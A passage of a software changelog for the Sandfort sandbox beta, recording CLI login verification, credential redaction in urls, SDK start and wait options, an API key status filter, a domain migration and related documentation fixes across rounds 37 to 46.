  - A url whose host is empty after userinfo removal (`http://user@`, `http://:80`) is rejected before
    any request as "is not a valid url (no host); nothing was sent", as a client error
    (`"source": "client"`). An IPv6 host in square brackets counts as a host; an invalid one gives
    the probe message "not a valid url".
  - Tests: seven older checks updated for the new fields and the new wording — six expect
    `key_status` in the json output (`tests/test_cli.py`, `tests/test_cli_r44.py`,
    `tests/test_cli_r45.py`; the 403 check now sends the server's envelope because without it the outcome is not
    `limited-scope`), and one expects "is not a valid url" instead of "did not answer the status
    endpoint" for an unclosed IPv6 bracket. Additionally, one call in `tests/test_cli_r44.py` was only
    reformatted. New cases are in `tests/test_cli_r46.py`.
  - Changed files: `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli.py`,
    `tests/test_cli_r44.py`, `tests/test_cli_r45.py`, `tests/test_cli_r46.py`.

#### Round 45 (after tag `v0.1.0-beta.44`)
All items were committed to main after commit `1d9d865` (round 44), in commit order: CLI
login and documentation. Each is derived from the diff of the named commit. There is no spec regeneration in this
round.
- **CLI: `sandfort login --verify-key`, a clean error for an invalid url, probe without userinfo and
  masked query values** (0262b29): the new `--verify-key` option sends, after the status check,
  one authenticated `GET /v1/sandboxes?limit=1` with the key being saved. A 2xx response prints
  `api key: verified (HTTP <code> on GET /v1/sandboxes)`; 403 saves the profile with a note that the key
  is valid but lacks the scope to read sandboxes; 401 saves nothing (the existing profile remains) and
  ends with exit code 1; any other status or a failed request also saves nothing.
  The option must not be combined with `--no-verify` (usage error). Without `--verify-key` a successful
  `login` prints an extra line `api key: NOT verified (...)`, because the status check does not prove
  that the key is valid. A url that `urlsplit` cannot parse (for example an unclosed IPv6
  bracket) now gives a clean `login` error instead of an exception, and nothing is saved. The status check
  request and the key check request are sent without the `user:password@` part of the url (no derived Basic
  header); `redact_userinfo` was replaced by the function `redact_url`, which besides userinfo also masks
  query parameter values (`k=***`) in the url printed in lines and errors, including
  the reason text. The url is still saved as entered (with whitespace and trailing slash trimmed).
  Changed files: `cli/src/sandfort_cli/sandboxes.py`, test `tests/test_cli_r45.py` (new).
- **Documentation: `--verify-key`, the exact meaning of "build unreported", `SANDFORT_CONFIG_DIR`,
  a warning about credentials in the url and the SDK key list filter**
  (a63080b): documentation only, no code changes.
  - `CHANGELOG.md`: the round 44 item for the documentation commit received the real hash (ee55d31).
  - `marketing/pilot/beta-connect-guide.md`, CLI section (`login`): described the
    `--verify-key` option (one authenticated call to list sandboxes after the status check; 403 saves
    the profile with a note about the limited scope; 401 saves nothing) and that without the option a successful `login` does not
    prove the key is valid, in line with the new `api key: NOT verified` line.
  - Guide, same section: a warning not to put credentials in the base url itself; the probe removes
    `user:password@` before every request and masks query values in printed urls, but the url
    is saved to the profile as entered (`redact_url`, `validate_base_url`).
  - Guide, paragraph on the build: "build unreported" refers to a `build_sha` value that is
    `null` (or empty or non-text); a response that is valid JSON but has no
    `build_sha` key is rejected as a document that is not a status (`probe_server`).
  - Guide, paragraph on profiles: `SANDFORT_CONFIG_DIR` is a supported way for the CLI to use a different profile directory
    (parallel accounts, test environments); default `~/.config/sandfort`, file
    `profile.json` (`cli/src/sandfort_cli/config.py`).
  - Guide, "Managing API keys": a sentence saying that `list_api_keys(status=...)` in the Python SDK accepts the same
    filter as the HTTP endpoint and the CLI, so revoked keys can also be listed from code.
- **CLI: the key check preserves the query from the base url, softer text for 403, earlier error for the option combination
  and the `key_verified` field in json output** (a4ccf87): `GET /v1/sandboxes?limit=1` with
  `--verify-key` now merges `limit=1` with the query already in the base url (`copy_merge_params`),
  instead of replacing it. A 403 response no longer claims the key is valid: the line reads
  `api key: the server answered 403 (HTTP 403 on GET /v1/sandboxes); the key is probably valid but
  lacks the sandbox read scope`, because the same response can also be returned by a proxy in front of the server; the profile is
  still saved. The errors `httpx.UnsupportedProtocol` and `httpx.InvalidURL` are now classified as
  a request that was never sent (`request_never_sent`, list `NEVER_SENT_ERRORS`), along with
  `ConnectError` and `ConnectTimeout`. The combination of `--verify-key` with `--no-verify` is rejected in the
  callback of both options, which are now `is_eager`, so the usage error (exit code
  2) arrives before any prompt for the url or key. A successful `login` in json mode returns the object
  `{"profile": ..., "key_verified": ...}`: `key_verified` is `true` after a confirmed key (2xx),
  the string `"limited-scope"` after a 403 response and `false` when the key was not checked (without
  `--verify-key`). Changed files: `cli/src/sandfort_cli/sandboxes.py`,
  `tests/test_cli_r45.py`.
- **Documentation: text for 403, paragraph on credentials in the url and the `key_verified` field**
  (8d69f4d): documentation only, no code changes.
  - `CHANGELOG.md`: the round 45 item for the documentation commit received the real hash (a63080b); added
    an item for a4ccf87.
  - `marketing/pilot/beta-connect-guide.md`, `login --verify-key`: the 403 item aligned with
    the softer CLI text from a4ccf87 (the server answered 403, the key is probably valid but lacks the scope
    to read sandboxes; the same response looks identical when returned by a proxy).
  - Guide, same section: documented the `key_verified` field in the json output of a successful `login`
    (`true`, `"limited-scope"`, `false`); the sentence about the `{"profile": ...}` object replaced with an exact
    description of both fields.
  - Guide, paragraph on credentials in the url: the sentence about the `exec` options (`--cwd`, `--timeout`, `-i`)
    split into its own paragraph, because it belonged to a different topic, and an overlong line was wrapped; no
    change of facts.

#### Round 44 (after tag `v0.1.0-beta.43`)
All items were committed to main after commit `0c40778` (round 43), in commit order: CLI
login and documentation. Each is derived from the diff of the named commit. There is no spec regeneration in this
round.
- **CLI: `sandfort login` checks `GET /v1/status` before saving the profile** (43f27bc): one
  unauthenticated `GET` to `<base-url>/v1/status` (timeout 5 s, no redirect following). A
  2xx response with a JSON object whose `data` field carries the key `build_sha` saves the profile and prints the line
  `server <base-url>: build <first 12 characters of build_sha>`, or `build unreported` when
  `build_sha` is empty or is not text. A connection error, a non-2xx response and a body that is not
  a status document save nothing (the existing profile remains) and end with exit code 1;
  the message names the url and suggests `--no-verify`. The new `--no-verify` option saves the profile without a request and
  prints `server <base-url>: not checked (--no-verify)`. Input is validated before the request (an invalid
  url or an empty key sends nothing), and with the global `--json` stdout remains the object
  `{"profile": ...}` without the build line. Behavior change: `login` against a server that does not respond no longer
  succeeds silently. Changed files: `cli/src/sandfort_cli/sandboxes.py`, test
  `tests/test_cli_r44.py` (new) and the existing `tests/test_cli.py`.
- **Documentation: correct recovery example, `status` query, key list visibility and login**
  (ee55d31; later additions to the same section in 1d9d865): documentation only, no code changes.
  - `CHANGELOG.md`: an outdated sentence in the round 43 item (the guide supposedly says that handle `start` does not
    accept `wait`) was replaced with a correct one; added a convention about the hash of a documentation item in the header.
  - `marketing/pilot/beta-connect-guide.md`, recovery after `sandbox_stopped`: the code block uses
    `sbx.start(wait=True, wait_timeout_s=60)`, like the sentence below it.
  - Guide, "Managing API keys": a sentence refers to the repeated query parameter rule (the
    last value applies) from the section on unknown query parameters.
  - Guide, "Managing API keys": a key with a label scope sees in the list only keys whose label scope
    contains all of its pairs (`ApiKeyAdminService.list_keys`, `src/sandfort/services/api_key_admin.py`
    and `matches` in `src/sandfort/auth/label_scope.py`); a key without labels, for example the bootstrap admin,
    is therefore not on such a list.
  - Guide, CLI section: described the check at `login` (status endpoint, build line,
    `--no-verify`) per 43f27bc.
- **CLI: hermetic `login` tests, userinfo removal from messages and a redirect hint**
  (f4bcef7): three existing `login` tests in `tests/test_cli.py` now pass `--no-verify`, so
  they do not depend on the status check (they send no request). The new `redact_userinfo` removes the
  `user:password@` part from the url in the check error (and in the reason text) and in the line
  `server <base-url>: ...` that `login` prints, so the password from the url does not reach stderr or
  the JSON error; the url is still saved as entered. A 3xx response on the check now gives the message
  "redirects are not followed" with a suggestion to use the final url as the base url (for example https),
  or `--no-verify`; other failures keep the earlier hint. Changed files:
  `cli/src/sandfort_cli/sandboxes.py`, `tests/test_cli.py`, `tests/test_cli_r44.py` (two new
  tests).

#### Round 43 (after tag `v0.1.0-beta.42`)
All items were committed to main after commit `626bfa9` (round 42), in commit order:
SDK start parity, CLI and SDK addition, infrastructure (retirement of the auxiliary domain) and documentation.
Each is derived from the diff of the named commit. There is no spec regeneration in this round.
- **SDK: `AsyncClient.start` gets `wait`, `wait_timeout_s` and `poll_interval_s` like `Client.start`,
  and an unusable timeout is rejected before the request** (1e65710): `await client.start(sandbox_id, wait=True,
  wait_timeout_s=...)` blocks until the sandbox reports `started`, with the same single timeout as in the synchronous
  client. With `wait=True`, a `wait_timeout_s` that is not a finite number greater than 0 raises `ValueError`
  before any request, in both `start` and `create_sandbox` (sync and async); without `wait` the timeout is not
  checked or used. A start request that exceeds the timeout raises `SandboxTimeoutError` with
  `sandbox_id` and `state` `None` (the start may complete on the server); a wait that times out carries
  the last seen state. Behavior change: a wait timeout of 0 or less (or a number that is not finite)
  on `create_sandbox` and `start` now raises `ValueError` before any request, whereas 0 and negative
  values previously came out as a false timeout after the POST. Changed files:
  `sdk/python/src/sandfort_sdk/` (`client.py`, `async_client.py`, `handles.py` with the shared
  timeout check `check_wait_budget`), test `tests/test_sdk_r43_start_parity.py` (new).
- **CLI and SDK: finite `--wait-timeout` and the `status` option on the key list** (42b2fb8): the CLI rejects
  a `--wait-timeout` that is not a finite number greater than 0 (usage error). `Client.list_api_keys` and
  `AsyncClient.list_api_keys` accept `status` (`"active"` or `"revoked"`) and send it to the server as
  a filter; any other value raises `ValueError` before the request, and without `status` no query is sent.
  `sandfort key list --status active|revoked` requests a subset from the server and replaces the default
  hiding of revoked keys (`--all` remains). An invalid value is a usage error. Changed
  files: `sdk/python/src/sandfort_sdk/` (`client.py`, `async_client.py`),
  `cli/src/sandfort_cli/` (`keys.py`, `sandboxes.py`), test `tests/test_cli_r43.py` (new).
- **Infrastructure: the auxiliary domain `*.sandfort.lokalasistent.com` was retired** (no commit in
  the repository; owner's decision): the hosts are no longer served. The beta is served only on `sandfort.dev`
  (`api.sandfort.dev`, `docs.sandfort.dev`, `sandfort.dev`, `*.preview.sandfort.dev`). The domain was
  auxiliary; the invite-only beta and all partners already use `sandfort.dev`. The 30-day notice period from round
  42 thereby ceased to apply. Documentation from this round names only `sandfort.dev`; earlier items
  of this file remain as history.
- **SDK: `Sandbox.start` and `AsyncSandbox.start` (handle) pass `wait` through** (78f60ac): a fix
  after review. `sbx.start(wait=True, wait_timeout_s=..., poll_interval_s=...)` passes
  the arguments to `Client.start` (or `AsyncClient.start`) through the handle's transport, so the same
  single timeout, the same `SandboxTimeoutError` and `SandboxFailedError`, and the same `ValueError` for an unusable
  timeout before the request apply; without `wait` the handle sends a single start request as before, and `info` is replaced
  with the response. Four timeout-check tests were adapted to use a real timeout instead of a
  replaced one. Changed files: `sdk/python/src/sandfort_sdk/sandbox.py`, tests
  `tests/test_sdk.py` (modified), `tests/test_sdk_r43_start_parity.py` (extended).
- **Documentation: only `sandfort.dev`, recovery after `sandbox_stopped`, repeated query parameter and key
  list** (5402c8d, additions in 0c40778): documentation only, no code changes.
  - `docs/beta-terms.md` and `marketing/pilot/beta-connect-guide.md`: transitional sentences about the old
    hosts and the 30-day notice for them were replaced with a single sentence that the beta is served only on
    `sandfort.dev`. The terms keep the general commitment that an endpoint change gets at least 30 days'
    notice via status notices and the support address.
  - Guide, section "Recovering after `sandbox_stopped`": a one-line restart
    `client.start(sandbox_id, wait=True, wait_timeout_s=...)` (the same on `AsyncClient`); a start that
    exceeds the timeout raises `SandboxTimeoutError`, and when the request itself times out, `state` is `None` and the start
    may complete on the server, so `get()` is checked if certainty is needed. (The original
    sentence that `Sandbox.start()` (handle) does not accept `wait` was replaced in 0c40778 with a description of the pass-through
    introduced by 78f60ac.) Alongside `sandbox start --wait` it is stated that on the
    hosted beta the start response is already `started`, so `--wait` is a safeguard for slower backends.
  - Guide: a repeated declared query parameter (e.g. `status` twice) is not an error, the last
    value applies; the unfiltered key list has no pagination and grows with revoked keys, so
    scripts should use `status=active`; SDK `list_api_keys(status=...)` and
    `sandfort key list --status` replace the claim that the SDK does not filter.

#### Round 42 (after tag `v0.1.0-beta.41`)
All items were committed to main after commit `c211ba4` (round 41), in commit order:
CLI `sandbox start --wait`, `status` filter on the API key list, spec regeneration,
documentation, a `start --wait` fix after review, and guide documentation. Each is derived from the diff of the named commit.
- **CLI: `sandfort sandbox start` gets `--wait` and `--wait-timeout` like `sandbox create`**
  (e13cdf7): with `--wait` the command, after the start request, waits for the sandbox to reach `started`, and
  `--wait-timeout` (seconds, must be > 0, default as in the SDK) limits the wait; one
  deadline, computed just before the start request, applies to both steps. Without `--wait` the behavior is unchanged.
  The description of the `--wait-timeout` option is extracted into a shared constant used by both `create` and `start`.
  Changed files: `cli/src/sandfort_cli/sandboxes.py`, test `tests/test_cli_r42.py` (new).
- **API: the API key list accepts a `status` filter (`active` or `revoked`)** (f559920):
  `GET /v1/api-keys?status=active` returns keys that are neither revoked nor expired, and
  `status=revoked` only revoked ones; without the parameter all keys are returned, including revoked and
  expired ones. Any other value gives 422. Filtering is done on the same `status` field carried by
  each response row, at the same moment. Changed files: `src/sandfort/api/routes/api_keys.py`,
  test `tests/test_api_keys.py`.
- **OpenAPI: spec regenerated after the `status` filter** (0801d3c): `openapi/sandfort.v1.json` gets
  a `status` query option on `GET /v1/api-keys`, an operation description, and a 422 response. The number of HTTP operations
  does not change.
- **Documentation: `sandfort --json version`, transition from old hosts, and the key recipe**
  (7c92bc3): documentation only, no code changes.
  - `marketing/pilot/beta-connect-guide.md`: alongside the installation check, the command
    `sandfort version` is described (CLI and SDK build, no network call); the JSON form is
    `sandfort --json version`, because the global flag goes before the subcommand, and
    `sandfort version --json` is a usage error. The JSON carries the full commit, the text line the first 12
    characters.
  - `docs/beta-terms.md` and `marketing/pilot/beta-connect-guide.md`: the transition sentence about the old
    hosts `*.sandfort.lokalasistent.com` is extended: both names serve the same organization, keys
    and audit log (one backend behind two names), and the old hosts get at least 30 days of
    notice through the status notice and the support address before being retired.
  - `docs/operations.md` (new key recipe): the call to list keys uses
    `?status=active`, and the instruction for `OLD_KEY_ID` stays on matching `name`/`prefix`, with
    "the active list" instead of the condition "status is not `revoked`".
  - `CHANGELOG.md`: the rule on round headings no longer requires renaming after the tag; corrected
    the description of round 41 (`sandfort --json version`).
- **CLI and SDK: `start --wait` uses the public SDK wait, and the deadline also covers the POST itself** (fc4c2b0,
  fix after review of commit e13cdf7): `Client.start(sandbox_id, wait=False,
  wait_timeout_s=None, poll_interval_s=...)` with `wait=True` blocks until the sandbox reports
  `started`; one deadline, computed just before the POST, limits the whole call. A timeout of the start request
  raises `SandboxTimeoutError` with the sandbox name (the start may complete on the server), and a sandbox
  that ends in `error` raises `SandboxFailedError` and is preserved. Without `wait` a single
  request is sent as before. CLI `_start` calls this method instead of the private `_wait_started` and `_fetch`.
  Changed files: `sdk/python/src/sandfort_sdk/client.py`, `cli/src/sandfort_cli/sandboxes.py`,
  tests `tests/test_sdk_r42_start_wait.py` (new) and `tests/test_cli_r42.py`.
- **Documentation: the partner guide teaches `sandbox start --wait` and the `status` filter on the key list**
  (626bfa9): documentation only, no code changes.
  `marketing/pilot/beta-connect-guide.md`: in the CLI section, the `sandbox start` description lists `--wait`
  and `--wait-timeout SECONDS` as in `create` (one deadline for the request and the wait; without `--wait` the command
  returns immediately) and an example; the section on key management states that
  `GET /v1/api-keys?status=active` (or `revoked`) filters the list and that any other value gives 422.

#### Round 41 (after tag `v0.1.0-beta.40`)
All items were committed to main after tag `v0.1.0-beta.40` (`94d4dc3`), in commit order:
documentation about the domain, the new CLI command `version` and its fix after review. Each is
derived from the diff of the named commit. The heading stays in the form "after tag" even when the tag of the round
is shipped.
- **Documentation: the hosted beta moved to the `sandfort.dev` domain** (ed9bc2f): documentation
  only, no code changes. An infrastructure change, not a product change: the API now answers at
  `https://api.sandfort.dev`, the documentation site at `https://docs.sandfort.dev`, the product site
  at `https://sandfort.dev`, and the sandbox preview URL addresses at
  `https://<port>-<sandbox-id>.preview.sandfort.dev`. The old hosts `*.sandfort.lokalasistent.com`
  run in parallel until further notice, so existing configurations keep working; new settings
  must use `sandfort.dev`. The addresses were replaced in `docs/beta-terms.md`,
  `docs/operations.md` (example `SANDFORT_URL`), `marketing/pilot/beta-connect-guide.md`,
  `sdk/typescript/README.md` and `media/presentations/pitch-deck-web.html`.
  - `docs/beta-terms.md` and `marketing/pilot/beta-connect-guide.md`: one transition sentence at
    the place where the base URL of the API is first introduced.
  - `marketing/pilot/beta-connect-guide.md`: the installation guide says that
    `sandfort_sdk.build_info()` prints the commit and tag of the wheel and that the one-line check comes down
    to comparing `build_info().commit` with `client.status().build_sha`; every beta wheel carries
    version `0.1.0`, so upgrading an existing venv requires `pip install --force-reinstall` (or
    a new venv), and `pip list` does not distinguish builds, while `build_info()` does.
- **CLI: the new `sandfort version` command prints the build identity of the CLI and SDK** (ff9a3c5):
  for each component (`cli`, `sdk`) a line is printed with the component name, the version from the metadata
  of the installed package (`unknown` when the metadata does not exist), and the commit and tag when the wheel carries
  the build resource; when the commit and tag are `None`, `unknown` and `untagged` are printed. The third line
  points to `GET /v1/status` (`build_sha`) for the server identity. When called as `sandfort --json version`
  (the global flag goes before the subcommand; `sandfort version --json` is a usage error)
  the command prints one object with the keys `cli` and `sdk`. The command makes no network call. The CLI package
  gets its own `build_info` module modeled on the SDK pattern from round 40: it reads the optional package
  resource `_build_info.json`, and the CLI wheel ships it when the release tool writes it (from
  `v0.1.0-beta.41`); the source checkout has no such resource. Changed files:
  `cli/src/sandfort_cli/build_info.py` (new), `cli/src/sandfort_cli/main.py`,
  `cli/pyproject.toml` (`artifacts` for the resource), test `tests/test_cli_version_r41.py` (new).
- **CLI: `sandfort version` also works with an SDK without `build_info`, with two tightened tests**
  (689be80): the dependency of the CLI on the SDK is not tied to a version, so an older
  SDK wheel without `sandfort_sdk.build_info` may be installed next to the CLI. In that case the command now
  reports all build fields for `sdk` as `None` (`unknown`, `untagged`) instead of failing;
  the SDK version is still read from the package metadata. Tests: the help check requires exactly one
  `version` line with the command description (previously it was enough for the word to appear anywhere in the output), and
  the exception in the missing-metadata test uses `importlib.metadata.PackageNotFoundError`
  instead of a re-export from the module; the new test `test_old_sdk_without_build_info_still_prints_version`
  covers plain and `--json` output. Changed files: `cli/src/sandfort_cli/main.py`,
  `tests/test_cli_version_r41.py`.

#### Round 40 (in the deployed tag `v0.1.0-beta.40`)
All items were committed to main after tag `v0.1.0-beta.39` (`0995a15`), and are part of build
`v0.1.0-beta.40` (`94d4dc3`, deployed 2026-11-09 10:00 UTC). Each is derived from the diff of
the named commit. Commits after `94d4dc3` are not in that tag (see round 41).
- **SDK: `sandfort_sdk.build_info()` returns the commit, tag and build time of the wheel** (f62f767): the new
  module `sdk/python/src/sandfort_sdk/build_info.py` reads the optional package resource
  `_build_info.json` that the release tool writes into the package directory immediately before building
  the wheel and removes after it. `build_info()` returns `BuildInfo(commit, tag, built_at)`; all three
  fields are `None` for a source checkout without that file, when the file is not readable or is not
  valid JSON, and for a key that is missing or is not a string. `build_info` and `BuildInfo` are
  exported from `sandfort_sdk`. `sdk/python/pyproject.toml` gets three lines; test
  `tests/test_sdk_build_info_r40.py`. The wheel from tag `v0.1.0-beta.40` is the first to carry this
  capability.
- **Documentation: comparison from wheels only, `build_info()`, create-key DELETE through a header file
  and mounting of the status notice** (46f52d9): documentation only,
  no code changes.
  - `docs/beta-terms.md` (section 5): a partner without a repository checkout compares `build_sha`
    from `GET /v1/status` with the commit from the release note `RELEASE.txt` shipped with the wheels
    (the instructions with `git rev-parse <tag>^{commit}` remain for readers with a checkout); from
    `v0.1.0-beta.40` the SDK itself reports the build through `sandfort_sdk.build_info()`.
  - `docs/operations.md`, create-key: the `DELETE` example uses `-H @header.txt` instead of
    `$(cat new.key)` in argv, in line with its own warning; the instruction for `OLD_KEY_ID` also requires
    that the `status` of the key is different from `revoked` (the key list includes revoked keys,
    multiple rows may have the same name, and deleting an already revoked key is 200 with no effect and
    leaves the real old key active).
  - `docs/operations.md`, status notice: the bind mount is a DIRECTORY
    `/home/sandfort/sandfort-notice` mounted read-only at `/etc/sandfort/notice`, so
    replacing a file inside it (editor, `sed -i`) is safe and the container sees the new inode; added
    idioms for writing (`echo`) and deleting (`:`); the generic example path aligned with
    the documented path in the container.

#### Round 39 (in the deployed tag `v0.1.0-beta.39`)
All items were committed to main after tag `v0.1.0-beta.38` (`3e87c6e`), and are part of build
`v0.1.0-beta.39` (`0995a15`, deployed 2026-11-09 09:22 UTC). Each is derived from the diff of
the named commit. Commits after `0995a15` are not in that tag (see round 40).
- **Cell execution stream: stderr from the first of two driver lines is held back, so
  the final sentence decides every outcome** (efcc597): on a streamed cell run, stderr is
  sent as it arrives up to the first of two lines that the run may rephrase: the line about
  the death of the sandbox and the sentence about the driver execution deadline ("the command was stopped after ...",
  with the seconds of the execution deadline and advice to allow more time). From that line on, stderr is
  held back, and the sentence from the final response arrives as the last stderr chunk, immediately before
  the `result` event. Therefore the streamed stderr equals the `stderr` of the result both in the outcome
  `context_lost` (hard kill, the kernel ignored the interrupt) and in the outcome of an interrupted context
  that is retained; a consumer that reads only chunks no longer sees the wrong sentence "allow more
  time" with the seconds of the execution deadline instead of the cell limit. Change to code and tests
  (`src/sandfort/toolbox/code_context_stream.py`; tests `tests/test_code_context_stream_r34.py`,
  `tests/test_named_contexts_r35.py`).
- **Documentation: no document names the current tag anymore; exit code 137 without
  a stop, redaction of its own digest, the location of the notice on the beta VM, and create-key**
  (449336d): documentation only, no code changes.
  - `docs/beta-terms.md` (section 5) and the header of this file: the sentences "current tag" and
    "previous tag" were deleted. A file inside the tagged commit cannot name its own tag, so
    each such sentence lagged one deployment behind (the same defect three rounds in a row).
    The rule that replaces them: the deployed build is read from `build_sha` in `GET /v1/status`, must
    equal the commit of the latest tag `v0.1.0-beta.<runda>` (an annotated tag is reduced with
    `^{commit}`), and `RELEASE.txt` in the delivery names the same tag and commit. The heading of round 38 now
    states the tag in which it was shipped (`v0.1.0-beta.38`, `3e87c6e`, deployed 2026-11-09 08:21 UTC).
  - `marketing/pilot/beta-connect-guide.md`: row 137 in the `exec` exit code table also covers
    killing of the process itself (`sandbox_stopped: false`, `stop_reason` `killed`), not only
    stopping of the sandbox; the paragraph on build log redaction states an exception to "your lines remain
    unchanged": `sha256:<64 hex>` from your own line (for example a pinned digest in the value of
    `ENV`) is replaced for keys with a label scope, except when it follows `=` or a word character.
  - `docs/operations.md`: status notice on the compose VM (the file
    `/home/sandfort/sandfort-notice/notice.txt` on the VM, mounted read-only into the `api`
    container at `/etc/sandfort/notice/notice.txt`, `SANDFORT_STATUS_NOTICE_FILE` in the beta compose
    overlay, which is an operator tool outside the repository; the production compose file deliberately has
    no such wiring); create-key: choosing `OLD_KEY_ID`, the definition of `SANDFORT_URL` and a warning that
    `$(cat new.key)` in argv is briefly visible in the process list on a shared host; the runbook heading
    no longer says "(Kubernetes)" because the document covers compose as well (`docs/beta-terms.md`,
    `marketing/pilot/beta-connect-guide.md`, `docs/operations.md`, `CHANGELOG.md`).

#### Round 38 (in the deployed tag `v0.1.0-beta.38`)
All items were committed to main after tag `v0.1.0-beta.37` (`e06722e`), and are part of build
`v0.1.0-beta.38` (`3e87c6e`, deployed 2026-11-09 08:21 UTC). Each is derived from the diff of
the named commit. Commits after `3e87c6e` are not in that tag (see round 39).
- **CI: Typer help stays plain text under `GITHUB_ACTIONS`, so the unit job is green again**
  (19bbefb): GitHub Actions sets `GITHUB_ACTIONS` (some runners also `FORCE_COLOR` or
  `PY_COLORS`), so `typer.rich_utils` turns on `FORCE_TERMINAL` and every `--help` and every usage error
  is drawn with ANSI codes and boxes. CLI tests check the plain text that a user without
  a tty sees. The shared pytest configuration module gets an `autouse` fixture with
  session scope that turns off `FORCE_TERMINAL` in `typer.rich_utils`. Tests only, no change to
  product code (`tests/conftest.py`).
- **CLI `exec`: the hint about a stopped sandbox starts on its own line when the remote stderr
  has no trailing newline** (5f12624): the sentence about the stop arrives without `\n` at the end, so
  the line "sandfort: the sandbox has stopped; start it again with: sandfort sandbox start <id>"
  was glued onto it. Now the CLI in text mode first closes the open stderr line, then
  prints the hint; stderr that already ends with a newline does not get an empty line, and when
  the timeout and the stop happen at the same time, the line is closed only once. With `--json` the output is
  unchanged. The exit code stays 137 (code 124 changes the exit code only when the command timed out and
  its remote exit code is 0; otherwise the remote code is passed through) (`cli/src/sandfort_cli/exec_cmd.py`;
  test `tests/test_cli.py`).
- **Build log for a key with a label scope: redaction also applies to "Removed intermediate container
  <12 hex>"** (fdb5abd): the live classic builder prints the past tense (" ---> Removed intermediate
  container <id>"), and the redaction from 225eae1 covered only "Removing". Now the 12 hexadecimal
  characters after both forms are replaced with the text "the built image", in log lines and in the `reason`
  of the final `state` event, regardless of letter case. A key without a label scope sees the lines
  unchanged, and hexadecimal text outside the anchors stays unchanged. The route description in the code lists
  both forms (`src/sandfort/api/routes/image_builds.py`; test
  `tests/test_image_build_scope_r35.py`).
- **OpenAPI: spec regenerated after the redaction description change** (3e1b457): mechanical regeneration,
  one line. The description of the route `GET /v1/images/builds/{snapshot_id}/logs` now lists "Removing
  intermediate container" and "Removed intermediate container" (`openapi/sandfort.v1.json`).
- **A streamed cell interrupted by delete or reset sends its "gone" line as the last
  stderr part, so the streamed stderr equals `result.stderr` in every ending** (d05c512):
  previously the leftover part of stderr was sent only when the channel had held the driver's death line. A delete
  or reset whose container disappeared without that line, as well as the sentence added by a timeout, did not
  reach the stream. Now, before the `result` event, the whole remaining part of stderr from the final
  response is sent. When the final stderr does not begin with the already sent text, nothing is sent (`result`
  carries the whole stderr) and a warning is logged. The helper function `_send_held` was renamed to
  `_send_stderr_tail` (`src/sandfort/toolbox/code_context_stream.py`; test
  `tests/test_named_contexts_r35.py`).
- **Documentation: stop reasons in the runbook, a notice step during upgrade,
  key handover in create-key, the 422 exception in the audit, and advice about a pool of sandboxes in the SDK**
  (3d89ec2): documentation only, no code changes.
  - `docs/operations.md`: the `sandbox_stopped` row in the reasons table covers a stop (by the caller
    or auto-stop) and death (resource limit or end of the main process); the new table "Sandbox stopped
    or died" distinguishes the two cases by the sentence in stderr, by the sandbox row (`error_code` is
    `null` after a stop, `container_exited` after death) and by the audit log (`sandbox.stop` for
    the key that stopped it, or `sandbox.drift_detected` with outcome `error`); a streamed
    cell interrupted by a stop ends with a plain `result` event, and `error` is reserved
    for driver errors. The deploy notice (waiting at least two minutes) is the first step
    of the upgrade, with a note that the notice automation lives outside the repository. `kubectl`
    commands apply to Kubernetes; the hosted beta runs under docker compose. For create-key,
    revoking the old key through the API with the new key was added (the admin CLI has no command for
    revocation), deleting the key file after handover, and the reverse order when the old key has leaked.
  - `docs/governance.md`: a 422 for a request body that is not valid JSON does not write a
    `request.denied` row (the body is rejected before the key is resolved); every other 422 after
    a valid key writes it.
  - `sdk/python/README.md`: parallel cells on a single sandbox share one kernel host, so for
    parallel work a pool of sandboxes should be used (`docs/operations.md`, `docs/governance.md`,
    `sdk/python/README.md`).
- **Documentation: pointers to the deployed `v0.1.0-beta.37`, the `exec` exit code table,
  builds across the scope boundary, and wording on redaction** (59de84c): documentation only, no change
  to code.
  - `CHANGELOG.md`: the header lists `v0.1.0-beta.37` (`e06722e`, deployed 2026-11-09 06:52 UTC)
    and says that the deployed build is read from `build_sha` in `GET /v1/status`; this round is separate
    from round 37, and the 225eae1 item notes that the "Removed" form was added only in fdb5abd.
  - `docs/beta-terms.md`: audit events on the beta are not deleted by retention (the setting is not
    set); they remain until the organization's data is deleted; build logs show the build steps,
    including `ENV` values, to every key of the organization, so an image spec must not carry
    secrets; section 5 lists `v0.1.0-beta.37` and `build_sha`, and names the release note `RELEASE.txt`.
  - `marketing/pilot/beta-connect-guide.md`: the `exec` exit code table gets row 137
    (a stop, auto-stop or limit interrupts the command; `sandbox_stopped: true`) and a more precise
    row 125, with a note that `cp` uses the same convention; a description of the hint about a stopped
    sandbox, the difference between a stop and death by `stop_reason`, a build by a key with a label scope
    (build names, logs and jobs are visible to all keys of the organization; the same specification
    returns someone else's build with `reused: true`), the "Removed intermediate container" form, equality
    of streamed stderr and `result.stderr`, auto-stop that does not wait for a command or cell, and the
    422 exception in the audit. The notes "arrives with the next beta tag" for round 37 items were removed because they are
    in beta.37 (`docs/beta-terms.md`, `marketing/pilot/beta-connect-guide.md`, `CHANGELOG.md`).
  - Fixes after the review of round 38 (documentation only): the guide (section 1) and the round 37 item
    now say that the release note is the file `RELEASE.txt`, which on beta.37 lists the commit and build time,
    and from `v0.1.0-beta.38` also the tag (as `docs/beta-terms.md`, section 5); in the item for
    5f12624 code 124 changes the exit code only when the command timed out and its remote exit code is 0,
    and otherwise the remote code is passed through (`cli/src/sandfort_cli/exec_cmd.py`, `CHANGELOG.md`,
    `marketing/pilot/beta-connect-guide.md`).

#### Round 37: actor in `sandbox.failed`, stop wording, cursor, SDK and CLI (in the deployed tag `v0.1.0-beta.37`)
All items were committed to main after the tag `v0.1.0-beta.36` (`41af222`), and are part of the build
`v0.1.0-beta.37` (`e06722e`, deployed 2026-11-09 06:52 UTC). Each one is derived from the diff of
the named commit. The exported `openapi/sandfort.v1.json` was regenerated in bb33b54 (description of the
stop reason).
- **Audit: `sandbox.failed` carries the actor that requested the operation; `sandbox.drift_detected` rows
  have the outcome `error`**: in the inline (job-less) flow the failure path did not receive an actor, so the row
  was written as `system`. Now the actor is read from the latest audit row `sandbox.create` or
  `sandbox.start` of the same sandbox (that row is written in the transaction of the request itself); without such a row
  the actor is still `system`. The `sandbox.drift_detected` rows written by the reconciler now have the
  outcome `error` (978ea62, `src/sandfort/services/sandbox_jobs.py`,
  `src/sandfort/workers/reconciler.py`; test `tests/test_sandbox_failed_audit_r36.py`).
- **A stopped sandbox is reported as stopped on `exec`, `code_run` and `run_stream`**:
  when the caller or auto-stop stops the sandbox while a command or cell is running, the response has
